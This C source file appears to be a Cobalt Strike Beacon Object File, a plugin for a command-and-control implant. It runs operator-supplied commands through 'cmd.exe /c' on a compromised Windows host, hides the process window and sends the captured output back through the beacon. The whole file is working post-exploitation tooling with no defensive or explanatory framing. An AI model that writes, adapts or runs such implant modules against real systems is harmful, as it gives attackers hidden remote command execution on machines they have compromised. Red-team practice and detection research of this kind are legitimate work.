#include <stdint.h>
#include <stddef.h>

typedef void*    HANDLE;
typedef int      BOOL;
typedef uint32_t DWORD;
typedef uint16_t WORD;
typedef unsigned char BYTE;

#define FALSE 0
#define TRUE  1
#define INFINITE 0xFFFFFFFF
#define STARTF_USESHOWWINDOW 0x00000001
#define STARTF_USESTDHANDLES 0x00000100
#define CREATE_NO_WINDOW     0x08000000
#define GENERIC_READ         0x80000000
#define FILE_SHARE_READ      0x00000001
#define FILE_SHARE_WRITE     0x00000002
#define OPEN_EXISTING        3
#define FILE_ATTRIBUTE_NORMAL 0x80
#define HANDLE_FLAG_INHERIT  0x00000001

typedef struct {
    DWORD nLength;
    void* lpSecurityDescriptor;
    BOOL  bInheritHandle;
} SECURITY_ATTRIBUTES;

/* x64 layout: sizeof == 104 */
typedef struct {
    DWORD  cb;
    char*  lpReserved;
    char*  lpDesktop;
    char*  lpTitle;
    DWORD  dwX;
    DWORD  dwY;
    DWORD  dwXSize;
    DWORD  dwYSize;
    DWORD  dwXCountChars;
    DWORD  dwYCountChars;
    DWORD  dwFillAttribute;
    DWORD  dwFlags;
    WORD   wShowWindow;
    WORD   cbReserved2;
    BYTE*  lpReserved2;
    HANDLE hStdInput;
    HANDLE hStdOutput;
    HANDLE hStdError;
} STARTUPINFOA;

typedef struct {
    HANDLE hProcess;
    HANDLE hThread;
    DWORD  dwProcessId;
    DWORD  dwThreadId;
} PROCESS_INFORMATION;

__declspec(dllimport) BOOL   CreatePipe(HANDLE* hReadPipe, HANDLE* hWritePipe, SECURITY_ATTRIBUTES* sa, DWORD nSize);
__declspec(dllimport) HANDLE CreateFileA(const char* name, DWORD access, DWORD share, SECURITY_ATTRIBUTES* sa, DWORD disp, DWORD flags, HANDLE tmpl);
__declspec(dllimport) BOOL   CreateProcessA(const char* app, char* cmdline, void* pa, void* ta, BOOL inherit, DWORD flags, void* env, const char* cwd, STARTUPINFOA* si, PROCESS_INFORMATION* pi);
__declspec(dllimport) BOOL   ReadFile(HANDLE h, void* buf, DWORD n, DWORD* got, void* ov);
__declspec(dllimport) DWORD  WaitForSingleObject(HANDLE h, DWORD ms);
__declspec(dllimport) BOOL   GetExitCodeProcess(HANDLE h, DWORD* code);
__declspec(dllimport) BOOL   CloseHandle(HANDLE h);
__declspec(dllimport) BOOL   SetHandleInformation(HANDLE h, DWORD mask, DWORD flags);
__declspec(dllimport) DWORD  GetLastError(void);

typedef struct { char *original; char *buffer; int length; int size; } datap;

__declspec(dllimport) void  BeaconDataParse(datap *p, char *b, int s);
__declspec(dllimport) char* BeaconDataExtract(datap *p, int *sz);
__declspec(dllimport) void  BeaconPrintf(int type, const char *fmt, ...);

static void zero_mem(void *p, size_t n) {
    unsigned char *b = (unsigned char*)p;
    for (size_t i = 0; i < n; i++) b[i] = 0;
}

void go(char *args, int length) {
    BeaconPrintf(0, "[dbg] args=%x len=%d\n",
             (unsigned)(uintptr_t)args, length);

    datap parser;
    BeaconDataParse(&parser, args, length);

    int cmd_len;
    char *cmd = BeaconDataExtract(&parser, &cmd_len);

    BeaconPrintf(0, "[dbg] cmd=%s cmd_len=%d\n",
                 cmd, cmd_len);

    if (!cmd || cmd_len <= 1) {
        BeaconPrintf(0, "[-] usage: cmd.o <command>\n");
        return;
    }

    /* build "cmd.exe /c <cmd>" */
    char cmdline[1024];
    const char *prefix = "cmd.exe /c ";
    int i = 0;
    while (prefix[i] && i < (int)sizeof(cmdline) - 1) { cmdline[i] = prefix[i]; i++; }
    int j = 0;
    while (cmd[j] && i < (int)sizeof(cmdline) - 1) { cmdline[i++] = cmd[j++]; }
    cmdline[i] = 0;

    BeaconPrintf(0, "[*] %s\n", cmdline);

    /* make pipe ends inheritable, but un-inherit the read end */
    SECURITY_ATTRIBUTES sa;
    sa.nLength = sizeof(sa);
    sa.lpSecurityDescriptor = NULL;
    sa.bInheritHandle = TRUE;

    HANDLE hRead = NULL, hWrite = NULL;
    if (!CreatePipe(&hRead, &hWrite, &sa, 0)) {
        BeaconPrintf(0, "[-] CreatePipe failed: err=%u\n", (unsigned)GetLastError());
        return;
    }
    SetHandleInformation(hRead, HANDLE_FLAG_INHERIT, 0);

    HANDLE hNul = CreateFileA("NUL", GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE,
                              &sa, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);

    STARTUPINFOA    si;
    PROCESS_INFORMATION pi;
    zero_mem(&si, sizeof(si));
    zero_mem(&pi, sizeof(pi));
    si.cb         = sizeof(si);
    si.dwFlags    = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW;
    si.wShowWindow = 0;                 /* SW_HIDE */
    si.hStdInput  = hNul;
    si.hStdOutput = hWrite;
    si.hStdError  = hWrite;

    BOOL ok = CreateProcessA(
        NULL, cmdline, NULL, NULL, TRUE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi
    );

    CloseHandle(hWrite);
    if (hNul) CloseHandle(hNul);

    if (!ok) {
        BeaconPrintf(0, "[-] CreateProcessA failed: err=%u\n", (unsigned)GetLastError());
        CloseHandle(hRead);
        return;
    }

    BeaconPrintf(0, "[+] pid=%u\n", (unsigned)pi.dwProcessId);

    /* forward child output. Keep each chunk < 1024 because loader's
       BeaconPrintf has a 1024-byte internal scratch buffer. */
    char  buf[1024];
    DWORD nread = 0;
    for (;;) {
        nread = 0;
        if (!ReadFile(hRead, buf, sizeof(buf) - 1, &nread, NULL)) break;
        if (nread == 0) break;
        buf[nread] = 0;
        BeaconPrintf(0, "%s", buf);
    }
    CloseHandle(hRead);

    WaitForSingleObject(pi.hProcess, INFINITE);
    DWORD exit_code = 0;
    GetExitCodeProcess(pi.hProcess, &exit_code);
    BeaconPrintf(0, "\n[*] exit=%u\n", (unsigned)exit_code);

    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
}